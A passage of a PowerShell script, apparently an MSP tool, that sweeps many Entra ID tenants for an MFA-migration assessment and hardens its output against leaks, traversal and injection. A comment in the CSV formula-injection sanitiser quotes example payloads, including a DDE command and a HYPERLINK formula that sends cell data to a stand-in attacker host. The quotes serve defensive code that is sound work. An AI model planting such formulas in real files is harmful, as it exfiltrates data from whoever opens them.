#Requires -Version 7.4
<#
.SYNOPSIS
    Runs the read-only Entra SMS/voice migration impact assessment across many tenants.

.DESCRIPTION
    Wrapper for Get-EntraSmsVoiceMigrationImpact.ps1 built for MSP scale. Produces one
    CSV per tenant plus a cross-tenant triage summary, and never aborts the sweep because
    a single tenant failed.

    Like the assessment itself, this performs read operations only.

    Every tenant gets a fresh Graph context. A reused session is the failure mode that
    writes one customer's identity posture into another customer's evidence folder, so
    the connection is torn down between tenants rather than trusted to expire.

.PARAMETER TenantId
    One or more tenant GUIDs or verified domains. Accepts pipeline input.

.PARAMETER TenantListPath
    Path to a CSV with a TenantId column, and optionally a CustomerName column used to
    name the per-tenant output folder. Alternative to -TenantId.

.PARAMETER TenantProfile
    One or more Tenant Profile names (<name>.profile.psd1 in the Tenant Profile folder). Each
    Tenant Profile supplies its tenant, customer, app registration, exclusions and ticket history
    location. Alternative to -TenantId and -TenantListPath.

.PARAMETER AllTenantProfiles
    Sweep every Tenant Profile in the Tenant Profile folder.

.PARAMETER TenantProfileRoot
    Folder that holds Tenant Profiles. Defaults to $env:ENTRA_SMSVOICE_PROFILE_ROOT, then
    a folder named profiles beside this script.

    In a Tenant Profile sweep, a Tenant Profile's own values win. -ClientId, -CertificateThumbprint and
    -ExcludeUpnPattern only fill in what a Tenant Profile leaves blank, so one shared app
    registration can still be given once. Every Tenant Profile is validated, and duplicate
    tenants are refused, before any tenant is contacted. Each tenant's output folder is
    named from its Tenant Profile name, which is unique, so several tenants of one customer
    (sharing a CustomerName) do not collide.

.PARAMETER ReportRoot
    Root directory for output. One subfolder per tenant. Point this at your protected
    client documentation store, never at a git working directory.

.PARAMETER ClientId
    App registration ID for unattended app-only runs. Requires -CertificateThumbprint.
    Omit both to use interactive delegated auth, which prompts once per tenant.

.PARAMETER CertificateThumbprint
    Certificate thumbprint for app-only authentication.

.PARAMETER AssessmentScriptPath
    Path to Get-EntraSmsVoiceMigrationImpact.ps1. Defaults to the same directory.

.PARAMETER IncludeUnaffected
    Passed through to the assessment. Produces a full inventory rather than only candidates.

.PARAMETER HtmlReport
    Passed through to the assessment. Also writes an HTML client report per tenant; by
    default a sweep produces the per-tenant assessment and action list spreadsheets only.

.PARAMETER ExportTickets
    Also writes a ticket queue per tenant. Ticket history is kept per tenant folder, so a
    repeat sweep raises tickets only for users who are new or who got worse.

.PARAMETER ThrottleLimit
    Tenants assessed concurrently, 1 to 16. Default 1, which is sequential.

    Each concurrent tenant runs in its own pwsh process, not a runspace.
    Microsoft.Graph.Authentication holds the signed-in context in process-wide state, so
    concurrent connections inside a single process can serve one customer's token to
    another customer's report. A process is the only safe isolation boundary here.

    Requires app-only authentication: interactive sign-in cannot be driven concurrently.

.PARAMETER SkipTenantLookup
    Tenant Profile sweeps only. Do not look up the tenant GUID behind each TenantId written as
    a domain. The lookup is an anonymous GET to login.microsoftonline.com (no credentials, not
    Microsoft Graph) that lets two Tenant Profiles naming one tenant, one by domain and one by
    GUID, be refused before anything connects. Use this offline; that duplicate is then caught
    only after connecting.

.PARAMETER Resume
    Skip tenants that already succeeded in the most recent SweepSummary_*.csv under
    -ReportRoot. For picking up an estate-wide run that died partway through, without
    re-reading the tenants that already produced evidence.

.EXAMPLE
    # Interactive, a handful of tenants
    .\Invoke-EntraSmsVoiceSweep.ps1 -TenantId contoso.onmicrosoft.com, fabrikam.onmicrosoft.com `
        -ReportRoot D:\ClientEvidence\EntraMigration

.EXAMPLE
    # Unattended sweep across the full estate
    .\Invoke-EntraSmsVoiceSweep.ps1 -TenantListPath .\tenants.csv `
        -ReportRoot D:\ClientEvidence\EntraMigration `
        -ClientId 11111111-1111-1111-1111-111111111111 `
        -CertificateThumbprint A1B2C3D4E5F60718293A4B5C6D7E8F9012345678

.EXAMPLE
    # Same sweep, six tenants at a time
    .\Invoke-EntraSmsVoiceSweep.ps1 -TenantListPath .\tenants.csv `
        -ReportRoot D:\ClientEvidence\EntraMigration `
        -ClientId 11111111-1111-1111-1111-111111111111 `
        -CertificateThumbprint A1B2C3D4E5F60718293A4B5C6D7E8F9012345678 `
        -ThrottleLimit 6

.EXAMPLE
    # It died at tenant 60 of 90. Pick up where it stopped.
    .\Invoke-EntraSmsVoiceSweep.ps1 -TenantListPath .\tenants.csv `
        -ReportRoot D:\ClientEvidence\EntraMigration `
        -ClientId 11111111-1111-1111-1111-111111111111 `
        -CertificateThumbprint A1B2C3D4E5F60718293A4B5C6D7E8F9012345678 `
        -ThrottleLimit 6 -Resume

.NOTES
    App-only runs require the six Graph permissions granted as APPLICATION permissions
    with admin consent in each tenant: Policy.Read.All, AuditLog.Read.All, User.Read.All,
    GroupMember.Read.All, RoleManagement.Read.Directory,
    PrivilegedEligibilitySchedule.Read.AzureADGroup. Without the last two, every tenant's
    privileged-account discovery is incomplete and its targeting exports are withheld.

    The cross-tenant summary CSV names customers and counts their weakest accounts.
    Treat it with the same handling as the per-tenant exports. See SECURITY.md.
#>

[CmdletBinding(DefaultParameterSetName = 'TenantList')]
param(
    [Parameter(Mandatory, ParameterSetName = 'TenantIds', ValueFromPipeline)]
    [ValidateNotNullOrEmpty()]
    [string[]]$TenantId,

    [Parameter(Mandatory, ParameterSetName = 'TenantList')]
    [ValidateScript({ Test-Path -LiteralPath $_ -PathType Leaf })]
    [string]$TenantListPath,

    [Parameter(Mandatory, ParameterSetName = 'TenantProfiles')]
    [ValidateNotNullOrEmpty()]
    [string[]]$TenantProfile,

    [Parameter(Mandatory, ParameterSetName = 'AllTenantProfiles')]
    [switch]$AllTenantProfiles,

    [Parameter(ParameterSetName = 'TenantProfiles')]
    [Parameter(ParameterSetName = 'AllTenantProfiles')]
    [string]$TenantProfileRoot,

    [Parameter(Mandatory)]
    [ValidateNotNullOrEmpty()]
    [string]$ReportRoot,

    [Parameter()]
    [ValidatePattern('^[0-9a-fA-F]{8}-([0-9a-fA-F]{4}-){3}[0-9a-fA-F]{12}$')]
    [string]$ClientId,

    [Parameter()]
    [ValidatePattern('^[0-9a-fA-F]{40}$')]
    [string]$CertificateThumbprint,

    [Parameter()]
    [ValidateNotNullOrEmpty()]
    [string]$AssessmentScriptPath = (Join-Path -Path $(if ($PSScriptRoot) { $PSScriptRoot } else { (Get-Location).Path }) -ChildPath 'Get-EntraSmsVoiceMigrationImpact.ps1'),

    [Parameter()]
    [switch]$IncludeUnaffected,

    # Skips the legacy per-user MFA read in every tenant. On by default; see the
    # assessment script for why. Setting this trades the one exposure the assessment
    # cannot otherwise see for a handful of Graph calls per tenant, which is rarely
    # the trade you want on an estate sweep.
    [Parameter()]
    [switch]$SkipLegacyPerUserMfa,

    # Passed through to the assessment. One convention usually covers a whole estate, so
    # this is set once for the sweep rather than per tenant.
    [Parameter()]
    [string[]]$ExcludeUpnPattern,

    # Also writes the HTML client report per tenant. Off by default: a sweep produces
    # spreadsheets, which is what gets attached to a ticket and worked from.
    [Parameter()]
    [switch]$HtmlReport,

    [Parameter()]
    [switch]$ExportTickets,

    [Parameter()]
    [ValidateRange(1, 500)]
    [int]$MaxIndividualTickets = 50,

    # Tenants assessed concurrently. Each one runs in its own pwsh process rather than a
    # runspace: Microsoft.Graph.Authentication holds the signed-in context in process-wide
    # state, so concurrent connections inside one process would let one customer's token
    # serve another customer's report. Process isolation is the only safe form of
    # parallelism here. Requires app-only authentication, because interactive sign-in
    # cannot be driven concurrently.
    [Parameter()]
    [ValidateRange(1, 16)]
    [int]$ThrottleLimit = 1,

    # Skip tenants that already succeeded in the most recent sweep summary under
    # -ReportRoot. For picking up an estate-wide run that died at tenant 60 of 90.
    [Parameter()]
    [switch]$Resume,

    [Parameter()]
    [switch]$SkipAclHardening,

    [Parameter()]
    [switch]$SkipTenantLookup
)

begin {
    Set-StrictMode -Version Latest
    $ErrorActionPreference = 'Stop'

    function ConvertTo-ConsoleSafeText {
        # Policy, strength and group names are typed by whoever administers the customer tenant,
        # and the console is where a technician reads the verdict. An ESC in a name is a terminal
        # escape sequence (recolor, rewrite the line above, retitle the window); a newline or
        # U+2028 forges a fake line such as a green "NO enabled policy" being absent; bidi
        # overrides reorder what is shown. Each becomes U+FFFD so the tampering stays visible
        # instead of silently vanishing. Display only: the CSVs keep the raw value.
        param([AllowNull()][AllowEmptyString()][string]$Text)
        if ([string]::IsNullOrEmpty($Text)) { return $Text }
        return [regex]::Replace($Text, '[\p{Cc}\u2028\u2029\u200E\u200F\u202A-\u202E\u2066-\u2069]', [string][char]0xFFFD)
    }

    function ConvertTo-SafeLabel {
        # Filesystem-safe folder name. Customer labels come from an operator-supplied CSV,
        # but that CSV may be generated from a PSA export, so treat it as untrusted input:
        # a label of "..\..\Windows\System32" would otherwise write outside ReportRoot.
        # Replace path characters, strip leading/trailing dots to kill traversal, then take
        # the leaf only.
        param([string]$Label)

        $safe = ($Label -replace '[\\/:*?"<>|]', '_').Trim().Trim('.')
        return [System.IO.Path]::GetFileName($safe)
    }

    function New-SweepTarget {
        # One shape for every tenant to assess, whichever way it was listed. Key names the
        # output folder and drives -Resume matching: the customer label for a tenant list,
        # the Tenant Profile name for a Tenant Profile sweep. Tenant Profile names are unique by construction,
        # where a CustomerName is shared by every tenant of a multi-tenant customer.
        param(
            [string]$TenantId,
            [string]$Label,
            [string]$TenantProfile = '',
            [string]$ClientId,
            [string]$CertificateThumbprint,
            [string[]]$ExcludeUpnPattern,
            [string]$TicketHistoryPath
        )
        [PSCustomObject]@{
            TenantId              = $TenantId
            Label                 = $Label
            Key                   = if ($TenantProfile) { $TenantProfile } else { $Label }
            TenantProfile         = $TenantProfile
            ClientId              = $ClientId
            CertificateThumbprint = $CertificateThumbprint
            ExcludeUpnPattern     = @($ExcludeUpnPattern | Where-Object { $_ })
            TicketHistoryPath     = $TicketHistoryPath
        }
    }

    if (-not (Test-Path -LiteralPath $AssessmentScriptPath -PathType Leaf)) {
        throw "Assessment script not found at $AssessmentScriptPath. Supply -AssessmentScriptPath."
    }

    # Tenant Profile loading lives in one shared file (docs/adr/0001-shared-tenant-profile-helper.md).
    $tenantProfileHelper = if ($PSScriptRoot) { Join-Path $PSScriptRoot 'EntraSmsVoice.TenantProfile.ps1' } else { $null }
    if (-not $tenantProfileHelper -or -not (Test-Path -LiteralPath $tenantProfileHelper -PathType Leaf)) {
        throw 'EntraSmsVoice.TenantProfile.ps1 was not found beside this script. Copy it alongside Invoke-EntraSmsVoiceSweep.ps1.'
    }
    . $tenantProfileHelper

    # Both or neither. A ClientId without a certificate silently falls back to an
    # interactive prompt, which is the opposite of what an unattended sweep needs.
    $useAppOnly = $PSBoundParameters.ContainsKey('ClientId') -or $PSBoundParameters.ContainsKey('CertificateThumbprint')
    if ($useAppOnly -and -not ($PSBoundParameters.ContainsKey('ClientId') -and $PSBoundParameters.ContainsKey('CertificateThumbprint'))) {
        throw 'App-only authentication requires both -ClientId and -CertificateThumbprint.'
    }

    $profileSweep = $PSCmdlet.ParameterSetName -in @('TenantProfiles', 'AllTenantProfiles')

    # In a Tenant Profile sweep each tenant can bring its own app registration, so whether the
    # sweep can run in parallel is decided per tenant once the Tenant Profiles are loaded.
    if ($ThrottleLimit -gt 1 -and -not $useAppOnly -and -not $profileSweep) {
        throw 'Parallel sweeps require app-only authentication (-ClientId and -CertificateThumbprint). Interactive sign-in cannot be driven concurrently; run with -ThrottleLimit 1.'
    }

    function New-ProtectedDirectory {
        # Creates a report folder, and each missing parent, owner-only. The files inside are
        # already private, but a folder New-Item creates takes the umask (0755 on most Linux
        # hosts) or the parent's inherited ACL, so any local account could list it -- and the
        # file names carry the customer label and say which file is the targeting list.
        #
        # Only levels this call creates are restricted. A folder that already exists was chosen
        # by the operator (C:\Reports, a home directory) and changing its permissions would be
        # a surprise this tool has no business springing. -SkipAclHardening, as everywhere,
        # leaves permissions as the location gives them.
        #
        # Under a shared parent (/tmp, a team share) another account can win the race and create
        # a level first, or plant a link where the folder should be. CreateDirectory succeeds
        # quietly on an existing folder, so without the checks below the reports would land in a
        # folder somebody else owns and can read. A level this call meant to create that already
        # exists, a link, or a folder owned by another account (Administrators is accepted on
        # Windows, where it owns folders an elevated operator creates) stops the run instead.
        param(
            [Parameter(Mandatory)][string]$Path,
            [switch]$SkipAclHardening
        )

        $assertOwned = {
            param([string]$Folder)
            $item = Get-Item -LiteralPath $Folder -Force -ErrorAction Stop
            if ($item.LinkType -or ($item.Attributes -band [System.IO.FileAttributes]::ReparsePoint)) {
                throw "Refusing to write reports into $Folder`: it is a link, so its contents would land wherever it points."
            }
            if ($IsWindows) {
                $owner = (Get-Acl -LiteralPath $Folder).GetOwner([System.Security.Principal.SecurityIdentifier]).Value
                $owned = $owner -in @([System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value, 'S-1-5-32-544')
            }
            else {
                $owned = [string]$item.User -eq [System.Environment]::UserName
            }
            if (-not $owned) {
                throw "Refusing to write reports into $Folder`: it is owned by another account, which could read them. Choose a folder this account owns."
            }
        }

        $full = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($Path)
        $missing = [System.Collections.Generic.List[string]]::new()
        $cursor = $full
        while ($cursor -and -not (Test-Path -LiteralPath $cursor)) {
            $missing.Insert(0, $cursor)
            $cursor = Split-Path -Parent $cursor
        }
        if ($missing.Count -eq 0 -and -not $SkipAclHardening) { & $assertOwned $full }

        foreach ($level in $missing) {
            if (-not $SkipAclHardening -and (Test-Path -LiteralPath $level)) {
                throw "Refusing to write reports into $level`: it appeared while this run was creating it, so another account may control it."
            }
            if (-not $IsWindows -and -not $SkipAclHardening) {
                # 0700 at creation, so there is no moment the folder is listable. The umask can
                # only narrow it further.
                [void][System.IO.Directory]::CreateDirectory($level, [System.IO.UnixFileMode]448)
            }
            else {
                New-Item -ItemType Directory -Path $level -Force | Out-Null
            }
            if (-not $SkipAclHardening) {
                & $assertOwned $level
                Protect-OutputFile -Path $level -Directory
            }
        }
    }

    function Write-ProtectedFile {
        # Every report file is written through here, so none is ever readable by another local
        # account, and none is ever visible under its real name half-written.
        #
        # Two failures this closes. A file created by Export-Csv or Set-Content takes the umask
        # (0644 on most Linux hosts, inherited ACLs on a Windows share), and used to be narrowed
        # only after every row was already in it -- anyone who opened it in that window kept the
        # handle and could read the lot. And a run stopped mid-write left a truncated CSV under
        # the final name, which looks exactly like a complete one.
        #
        # So: create an empty temporary file beside the target, private from the moment it
        # exists (0600 or an owner-only ACL at creation, then Protect-OutputFile), write into
        # it, and rename it over the target only once the write has finished. A rename within
        # one folder replaces the old file in one step and keeps the new file's permissions.
        param(
            [Parameter(Mandatory)][string]$TargetPath,
            # Receives the temporary path and writes the content to it. Must not refer to
            # $TargetPath: the caller's own variables are visible to it, this one is not its own.
            [Parameter(Mandatory)][scriptblock]$Writer,
            [switch]$SkipAclHardening
        )

        # Resolved to a full path first: the .NET calls below resolve a relative path against the
        # process directory, which is not PowerShell's current location.
        $target = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($TargetPath)
        if (Test-Path -LiteralPath $target -PathType Container) {
            throw "Cannot write $target`: a folder already has that name."
        }
        $directory = Split-Path -Parent $target
        New-ProtectedDirectory -Path $directory -SkipAclHardening:$SkipAclHardening
        $temp = Join-Path $directory ('.{0}.{1}.partial' -f [System.IO.Path]::GetFileName($target), [guid]::NewGuid().ToString('n'))

        $currentSid = if ($IsWindows) { [System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value }
        $allowedSids = @($currentSid, 'S-1-5-32-544')

        # Created already private rather than narrowed afterwards. On Linux and macOS that is
        # mode 0600 at creation (.NET 7, so PowerShell 7.3+; resolved by name so this still
        # parses on an older PowerShell). On Windows the file is created with an owner-only,
        # non-inheriting ACL: created plainly it would inherit the folder's ACL for the moment
        # before Protect-OutputFile ran, and anyone allowed by it could open a handle then and
        # keep it while the report was written.
        $optionsType = 'System.IO.FileStreamOptions' -as [type]
        $modeType = 'System.IO.UnixFileMode' -as [type]
        if (-not $IsWindows -and -not $SkipAclHardening -and $optionsType -and $modeType -and $optionsType.GetProperty('UnixCreateMode')) {
            $options = $optionsType::new()
            $options.Mode = [System.IO.FileMode]::CreateNew
            $options.Access = [System.IO.FileAccess]::Write
            $options.UnixCreateMode = [Enum]::ToObject($modeType, 384)
            [System.IO.FileStream]::new($temp, $options).Dispose()
        }
        elseif ($IsWindows -and -not $SkipAclHardening) {
            $security = [System.Security.AccessControl.FileSecurity]::new()
            $security.SetAccessRuleProtection($true, $false)
            foreach ($sid in $allowedSids) {
                $security.AddAccessRule([System.Security.AccessControl.FileSystemAccessRule]::new(
                        [System.Security.Principal.SecurityIdentifier]::new($sid),
                        [System.Security.AccessControl.FileSystemRights]::FullControl,
                        [System.Security.AccessControl.AccessControlType]::Allow))
            }
            [System.IO.FileSystemAclExtensions]::Create(
                [System.IO.FileInfo]::new($temp), [System.IO.FileMode]::CreateNew,
                [System.Security.AccessControl.FileSystemRights]::Write, [System.IO.FileShare]::None,
                4096, [System.IO.FileOptions]::None, $security).Dispose()
        }
        else {
            [System.IO.File]::Open($temp, [System.IO.FileMode]::CreateNew, [System.IO.FileAccess]::Write).Dispose()
        }

        # Checked before the write and again before the rename. The second check is for the
        # Writer's window: another process with rights in the folder could swap the temporary
        # file for a link or a file of its own, and the rename would then publish whatever that
        # is under the report's name. So it must still be a plain file, owned by this account,
        # and private.
        $assertPrivate = {
            param([string]$File)
            $private = $false
            try {
                $item = Get-Item -LiteralPath $File -Force -ErrorAction Stop
                $plain = -not $item.PSIsContainer -and -not $item.LinkType -and
                    -not ($item.Attributes -band [System.IO.FileAttributes]::ReparsePoint)
                if ($plain -and $IsWindows) {
                    $acl = Get-Acl -LiteralPath $File
                    $rules = @($acl.GetAccessRules($true, $true, [System.Security.Principal.SecurityIdentifier]))
                    $private = $acl.GetOwner([System.Security.Principal.SecurityIdentifier]).Value -in $allowedSids -and
                        $acl.AreAccessRulesProtected -and $rules.Count -gt 0 -and
                        @($rules | Where-Object { $_.IdentityReference.Value -notin $allowedSids }).Count -eq 0
                }
                elseif ($plain -and $modeType) {
                    $private = [string]$item.User -eq [System.Environment]::UserName -and
                        [int]([System.IO.FileInfo]::new($File).UnixFileMode) -eq 384
                }
            }
            catch { $private = $false }
            if (-not $private) {
                throw "Could not keep $TargetPath restricted to this account, so nothing was written to it. Write to a filesystem that supports permissions in a folder no other account can write to, run on PowerShell 7.3 or later on Linux and macOS, or pass -SkipAclHardening to accept the default permissions knowingly."
            }
        }

        try {
            # Narrowed while still empty, and checked: nothing is written until the file is
            # verifiably private. Protect-OutputFile only warns when a filesystem refuses a
            # permission change, which is right for a finished file but not here, where it would
            # mean writing the report into a file anyone can read. Writing into an existing file
            # keeps its permissions, and so does the rename below.
            if (-not $SkipAclHardening) {
                Protect-OutputFile -Path $temp
                & $assertPrivate $temp
            }
            & $Writer $temp
            if (-not $SkipAclHardening) { & $assertPrivate $temp }
            # File.Move rather than Move-Item: Move-Item puts the file INSIDE a folder of that
            # name instead of failing, and overwrite:$true is a single rename on the same volume.
            [System.IO.File]::Move($temp, $target, $true)
        }
        catch {
            Remove-Item -LiteralPath $temp -Force -ErrorAction SilentlyContinue
            throw
        }
    }


    # One reading of the clock for the whole sweep: the file stamp and the date-dependent
    # advice at the end describe the same moment, even for a sweep that runs past midnight.
    $sweepStart = Get-Date
    $runStamp = $sweepStart.ToString('yyyyMMdd_HHmmss', [cultureinfo]::InvariantCulture)
    $targets = [System.Collections.Generic.List[object]]::new()

    if ($PSCmdlet.ParameterSetName -eq 'TenantList') {
        $listRows = Import-Csv -LiteralPath $TenantListPath
        if (-not ($listRows | Get-Member -Name TenantId -MemberType NoteProperty)) {
            throw "$TenantListPath must contain a TenantId column."
        }
        foreach ($row in $listRows) {
            $label = if (($row | Get-Member -Name CustomerName) -and $row.CustomerName) { $row.CustomerName } else { $row.TenantId }
            $targets.Add((New-SweepTarget -TenantId $row.TenantId -Label $label))
        }
    }

    if ($profileSweep) {
        # Every Tenant Profile is validated, and duplicate tenants refused, here -- before the
        # first tenant is contacted. A bad Tenant Profile at position 40 must not surface after
        # 39 tenants have been assessed.
        $loadArgs = @{
            Root             = $TenantProfileRoot
            SkipAclHardening = $SkipAclHardening
            ResolveTenantId  = -not $SkipTenantLookup
        }
        if (-not $AllTenantProfiles) { $loadArgs.Name = $TenantProfile }
        $loaded = @(Get-TenantProfile @loadArgs)
        if ($loaded.Count -eq 0) { throw "No Tenant Profiles found in '$(Get-TenantProfileRoot -Root $TenantProfileRoot)'." }

        # Sweep-wide values only fill in what a Tenant Profile leaves blank (Mode Sweep).
        $sweepWide = @{}
        foreach ($key in 'ClientId', 'CertificateThumbprint', 'ExcludeUpnPattern') {
            if ($PSBoundParameters.ContainsKey($key)) { $sweepWide[$key] = $PSBoundParameters[$key] }
        }

        foreach ($loadedProfile in $loaded) {
            $settings = Merge-TenantProfileSetting -TenantProfile $loadedProfile -Parameter $sweepWide -Mode Sweep
            if ($ThrottleLimit -gt 1 -and -not $settings.CertificateThumbprint) {
                throw "Parallel sweeps require app-only authentication for every tenant, and Tenant Profile '$($settings.TenantProfile)' has no ClientId and CertificateThumbprint. Add them to the Tenant Profile, pass them to the sweep, or run with -ThrottleLimit 1."
            }
            $targets.Add((New-SweepTarget -TenantId $settings.TenantId -Label $settings.CustomerName `
                        -TenantProfile $settings.TenantProfile -ClientId $settings.ClientId `
                        -CertificateThumbprint $settings.CertificateThumbprint `
                        -ExcludeUpnPattern $settings.ExcludeUpnPattern -TicketHistoryPath $settings.TicketHistoryPath))
        }
    }
}

process {
    if ($PSCmdlet.ParameterSetName -eq 'TenantIds') {
        foreach ($id in $TenantId) {
            $targets.Add((New-SweepTarget -TenantId $id -Label $id))
        }
    }
}

end {
    if ($targets.Count -eq 0) { throw 'No tenants to assess.' }

    # The customer label is the only thing identifying a tenant in the output folder name,
    # the summary row, and the -Resume match. Two tenants sharing one label is therefore
    # not a cosmetic problem: the second run overwrites the first tenant's evidence, and a
    # resumed sweep marks one tenant complete on the other's results. Two labels that
    # differ only in characters the sanitizer strips collide the same way, so the check is
    # on the sanitized form. Fail here, before any tenant is contacted.
    #
    # The folder name is fixed here, once, and carried on the target. A label that sanitizes
    # away to nothing falls back to tenant_<position>, and that fallback joins the check:
    # a tenant literally labelled "tenant_2" would otherwise share a folder with the second
    # tenant's fallback. Fixing it here also keeps the fallback stable when -Resume drops
    # finished tenants and the positions of the rest shift. The raw key is checked as well,
    # because -Resume matches on it: two keys that both sanitize to nothing get distinct
    # fallback folders but would still resume as one tenant.
    $labelOwners = @{}
    $keyOwners = @{}
    $position = 0
    foreach ($target in $targets) {
        $position++
        $rawKey = [string]$target.Key
        if ($keyOwners.ContainsKey($rawKey)) {
            throw ("Two tenants share the customer label '$(ConvertTo-ConsoleSafeText $rawKey)': $($keyOwners[$rawKey]) and $($target.TenantId). " +
                'Labels name the output folder and drive -Resume matching, so duplicates overwrite one tenant with another. ' +
                'Give each tenant a distinct CustomerName in the tenant list.')
        }
        $keyOwners[$rawKey] = [string]$target.TenantId

        $safe = ConvertTo-SafeLabel -Label $rawKey
        if ([string]::IsNullOrWhiteSpace($safe)) { $safe = "tenant_$position" }
        $target | Add-Member -NotePropertyName FolderLabel -NotePropertyValue $safe -Force
        if ($labelOwners.ContainsKey($safe)) {
            throw ("Two tenants share the customer label '$(ConvertTo-ConsoleSafeText $safe)': $($labelOwners[$safe]) and $($target.TenantId). " +
                'Labels name the output folder and drive -Resume matching, so duplicates overwrite one tenant with another. ' +
                'Give each tenant a distinct CustomerName in the tenant list.')
        }
        $labelOwners[$safe] = [string]$target.TenantId
    }

    function Protect-OutputFile {
        # Every artefact this script writes is a targeting list: it names privileged accounts
        # and states which of them lack a phishing-resistant method. A new file takes its
        # permissions from where it lands -- on a shared reports folder that can mean everyone,
        # and on Linux or macOS it means whatever the umask allows, which on most distributions
        # leaves the file world-readable.
        #
        # Windows: break inheritance, then grant the file owner and local Administrators only.
        # Linux and macOS: 0600 for a file, 0700 for a directory. The API that sets it arrived
        # in .NET 7; every supported runtime (#Requires 7.4) has it.
        param(
            [Parameter(Mandatory)][string]$Path,
            [switch]$Directory
        )

        try {
            if ($IsWindows) {
                $acl = Get-Acl -LiteralPath $Path
                $acl.SetAccessRuleProtection($true, $false)   # break inheritance, drop inherited rules
                foreach ($existing in @($acl.Access)) { [void]$acl.RemoveAccessRule($existing) }

                $identities = @(
                    [System.Security.Principal.WindowsIdentity]::GetCurrent().User
                    (New-Object System.Security.Principal.SecurityIdentifier 'S-1-5-32-544')  # BUILTIN\Administrators
                )
                foreach ($identity in $identities) {
                    $acl.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule(
                        $identity, 'FullControl', 'Allow')))
                }
                Set-Acl -LiteralPath $Path -AclObject $acl
                return
            }

            # 0600 (384) for a file, 0700 (448) for a directory: a directory needs the execute
            # bit or its owner cannot open it, which would break the sweep rather than protect
            # it. File::SetUnixFileMode is the setter for both; there is no Directory:: form.
            $mode = [System.IO.UnixFileMode]$(if ($Directory) { 448 } else { 384 })
            [System.IO.File]::SetUnixFileMode($Path, $mode)
        }
        catch {
            # Network shares, FAT volumes, and some container filesystems reject permission
            # changes outright. Warn rather than fail: losing the report is worse than losing
            # the hardening, but the operator has to know which of the two they got.
            Write-Warning "Could not restrict permissions on $Path. Verify access controls manually. $($_.Exception.Message)"
        }
    }

    function New-PrivateHandoffDirectory {
        # The concurrent sweep's handoff folder: each child's splatted parameters (tenant,
        # app registration, certificate thumbprint, output path) and its summary pass through
        # it. It sits in the temp directory, which on Linux and macOS every local account can
        # write to.
        #
        # The folder used to be named from the clock (EntraSweep_<yyyyMMdd_HHmmss>) and made
        # with New-Item -Force, which accepts a folder or a symlink that is already there, and
        # a failure to restrict it was only a warning. Another local account could plant that
        # name first, read the parameters, or swap them before the child read them. Now:
        #
        #   - the name carries a random GUID, so it cannot be planted in advance;
        #   - anything already at that path, a link included, is refused;
        #   - on Linux and macOS it is created 0700 in the same call, and on
        #     Windows it is restricted to the owner and Administrators before it is returned;
        #   - the result is checked, and a folder that is not private is removed and the
        #     sweep stops, before a single parameter is written into it.
        #
        # -SkipAclHardening skips the restriction and the check, as everywhere else.
        param(
            [Parameter(Mandatory)][string]$Parent,
            # Injected only by tests, to point at a path they have already occupied.
            [string]$Name = ('EntraSweep_' + [guid]::NewGuid().ToString('n')),
            [switch]$SkipAclHardening
        )

        $path = Join-Path $Parent $Name
        # Get-Item -Force sees a dangling link too, which Test-Path does not.
        if (Get-Item -LiteralPath $path -Force -ErrorAction SilentlyContinue) {
            throw "Refusing to use $path for the sweep handoff: something already exists there."
        }

        # On Linux and macOS the folder is created 0700 in the same call, including under
        # -SkipAclHardening: that switch exists for report folders on filesystems that refuse
        # permission changes, not for a folder in the shared temp directory that says which
        # tenant each child reads.
        if (-not $IsWindows) {
            [void][System.IO.Directory]::CreateDirectory($path, [System.IO.UnixFileMode]448)
        }
        else {
            # No -Force: an existing folder is an error, never adopted.
            New-Item -ItemType Directory -Path $path -ErrorAction Stop | Out-Null
        }

        try {
            $item = Get-Item -LiteralPath $path -Force
            if ($item.LinkType -or ($item.Attributes -band [System.IO.FileAttributes]::ReparsePoint)) {
                throw "$path is a link, not a folder this sweep created."
            }
            if (-not $SkipAclHardening) {
                Protect-OutputFile -Path $path -Directory
                $private = if ($IsWindows) {
                    $acl = Get-Acl -LiteralPath $path
                    $allowed = @(
                        [System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value
                        'S-1-5-32-544'
                    )
                    $rules = @($acl.GetAccessRules($true, $true, [System.Security.Principal.SecurityIdentifier]))
                    $acl.AreAccessRulesProtected -and $rules.Count -gt 0 -and
                        @($rules | Where-Object { $_.IdentityReference.Value -notin $allowed }).Count -eq 0
                }
                else {
                    [int]([System.IO.DirectoryInfo]::new($path).UnixFileMode) -eq 448
                }
                if (-not $private) {
                    throw "Could not make $path private to this account, so nothing was written into it."
                }
            }
        }
        catch {
            Remove-Item -LiteralPath $path -Recurse -Force -ErrorAction SilentlyContinue
            throw
        }

        return $path
    }

    function Protect-CsvInjection {
        # CSV/formula injection. A display name of "=cmd|'/c calc'!A1" or
        # "=HYPERLINK(""http://attacker/""&A1,""Click"")" executes when the report is opened in
        # Excel, exfiltrating the row it sits next to. Display names are attacker-influenceable
        # in tenants that allow self-service profile edits or B2B invites, and this report is
        # specifically a file that a manager will open in Excel. Prefixing the value with a
        # single quote makes Excel treat it as literal text.
        #
        # The trigger is looked for past any leading whitespace or control characters, and in
        # its full-width forms (U+FF1D, U+FF0B, U+FF0D, U+FF20) as well. That part is
        # precautionary: LibreOffice 24.2 was observed to evaluate only an unpadded "=", and
        # Excel's handling of padded or full-width triggers has not been verified. A value is
        # only ever prefixed, never altered, so nothing a reader needs is lost.
        #
        # Applied at export time only, so in-memory objects stay pristine for the HTML path,
        # which has its own encoding. Identical copies live in the sweep and the comparison
        # script; tests/Sanitization.Tests.ps1 keeps them identical.
        param([Parameter(ValueFromPipeline)][object]$InputObject)

        process {
            $triggers = @('=', '+', '-', '@', [char]0xFF1D, [char]0xFF0B, [char]0xFF0D, [char]0xFF20)
            $clone = [ordered]@{}
            foreach ($property in $InputObject.PSObject.Properties) {
                $value = $property.Value
                if ($value -is [string] -and $value.Length -gt 0) {
                    $lead = $null
                    foreach ($character in $value.ToCharArray()) {
                        if (-not ([char]::IsWhiteSpace($character) -or [char]::IsControl($character))) { $lead = $character; break }
                    }
                    $startsHidden = [char]::IsWhiteSpace($value[0]) -or [char]::IsControl($value[0])
                    if ($value[0] -in $triggers -or $value[0] -in @([char]9, [char]10, [char]13) -or
                        ($startsHidden -and $null -ne $lead -and $lead -in $triggers)) {
                        $value = "'" + $value
                    }
                }
                $clone[$property.Name] = $value
            }
